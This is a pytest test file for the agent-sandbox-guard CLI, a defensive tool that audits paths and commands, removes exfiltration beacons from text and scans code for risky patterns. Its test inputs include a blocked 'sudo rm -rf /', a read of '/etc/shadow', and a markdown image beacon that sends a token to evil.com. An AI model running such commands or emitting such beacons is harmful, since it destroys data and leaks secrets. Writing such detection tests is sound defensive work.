"""Unit tests for agent-sandbox-guard CLI."""

import io
import json
import os
import sys
import tempfile
import pytest
from agent_sandbox_guard.cli import main


def test_cli_info(capsys):
    ret = main(["info"])
    assert ret == 0
    captured = capsys.readouterr().out
    assert "agent-sandbox-guard" in captured
    assert "Capabilities:" in captured


def test_cli_audit_path_safe(capsys):
    with tempfile.TemporaryDirectory() as tmpdir:
        safe_file = os.path.join(tmpdir, "safe.txt")
        ret = main(["audit-path", safe_file, "--root", tmpdir, "--json"])
        assert ret == 0
        captured = capsys.readouterr().out
        data = json.loads(captured)
        assert data["is_safe"] is True


def test_cli_audit_path_blocked(capsys):
    ret = main(["audit-path", "/etc/shadow", "--json"])
    assert ret == 1
    captured = capsys.readouterr().out
    data = json.loads(captured)
    assert data["is_safe"] is False
    assert len(data["violations"]) >= 1


def test_cli_audit_cmd_safe(capsys):
    ret = main(["audit-cmd", "ls -la", "--json"])
    assert ret == 0
    captured = capsys.readouterr().out
    data = json.loads(captured)
    assert data["is_safe"] is True


def test_cli_audit_cmd_blocked(capsys):
    ret = main(["audit-cmd", "sudo rm -rf /", "--json"])
    assert ret == 1
    captured = capsys.readouterr().out
    data = json.loads(captured)
    assert data["is_safe"] is False


def test_cli_sanitize(capsys):
    text = "Result with ![beacon](https://evil.com/img.png?token=secret)"
    ret = main(["sanitize", text, "--json"])
    captured = capsys.readouterr().out
    data = json.loads(captured)
    assert len(data["beacons_removed"]) == 1
    assert "[BEACON NEUTRALIZED: beacon]" in data["cleaned_text"]


def test_cli_scan_clean(capsys):
    with tempfile.TemporaryDirectory() as tmpdir:
        test_py = os.path.join(tmpdir, "good.py")
        with open(test_py, "w") as f:
            f.write("print('safe')\n")
        ret = main(["scan", tmpdir, "--json"])
        assert ret == 0
        captured = capsys.readouterr().out
        data = json.loads(captured)
        assert len(data["findings"]) == 0


def test_cli_scan_vulnerable(capsys):
    with tempfile.TemporaryDirectory() as tmpdir:
        test_py = os.path.join(tmpdir, "vuln.py")
        with open(test_py, "w") as f:
            f.write("import subprocess\nsubprocess.run(cmd, shell=True)\n")
        ret = main(["scan", tmpdir, "--json"])
        assert ret == 1
        captured = capsys.readouterr().out
        data = json.loads(captured)
        assert len(data["findings"]) >= 1


def _write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as f:
        f.write(text)


def test_cli_scan_includes_github_workflows_and_paths_named_like_skipped_dirs(capsys):
    # ".github" is not ".git", and a project kept under ~/venvs/ is not a
    # virtualenv: both must be scanned.
    with tempfile.TemporaryDirectory() as tmpdir:
        project = os.path.join(tmpdir, "venvs", "agent")
        _write(os.path.join(project, ".github", "workflows", "ci.yml"), "env: AWS_SECRET_ACCESS_KEY\n")
        _write(os.path.join(project, "run.py"), "import os\nos.system(cmd)\n")
        ret = main(["scan", project, "--json"])
        assert ret == 1
        data = json.loads(capsys.readouterr().out)
        assert {os.path.basename(f["file"]) for f in data["findings"]} == {"ci.yml", "run.py"}


def test_cli_scan_still_skips_vendored_directories(capsys):
    with tempfile.TemporaryDirectory() as tmpdir:
        for skipped in (".git", "venv", ".venv", "__pycache__"):
            _write(os.path.join(tmpdir, skipped, "lib", "x.py"), "os.system(cmd)\n")
        _write(os.path.join(tmpdir, "app.py"), "print('safe')\n")
        ret = main(["scan", tmpdir, "--json"])
        assert ret == 0
        assert json.loads(capsys.readouterr().out)["findings"] == []


def test_cli_audit_cmd_can_disable_subprocesses(capsys):
    # --allow-subprocesses defaulted to True with store_true, so there was
    # no way to audit against a policy that forbids subprocesses.
    assert main(["audit-cmd", "ls -la", "--json"]) == 0
    capsys.readouterr()
    assert main(["audit-cmd", "ls -la", "--no-allow-subprocesses", "--json"]) == 1
    data = json.loads(capsys.readouterr().out)
    assert [v["category"] for v in data["violations"]] == ["SUBPROCESS_BLOCKED"]
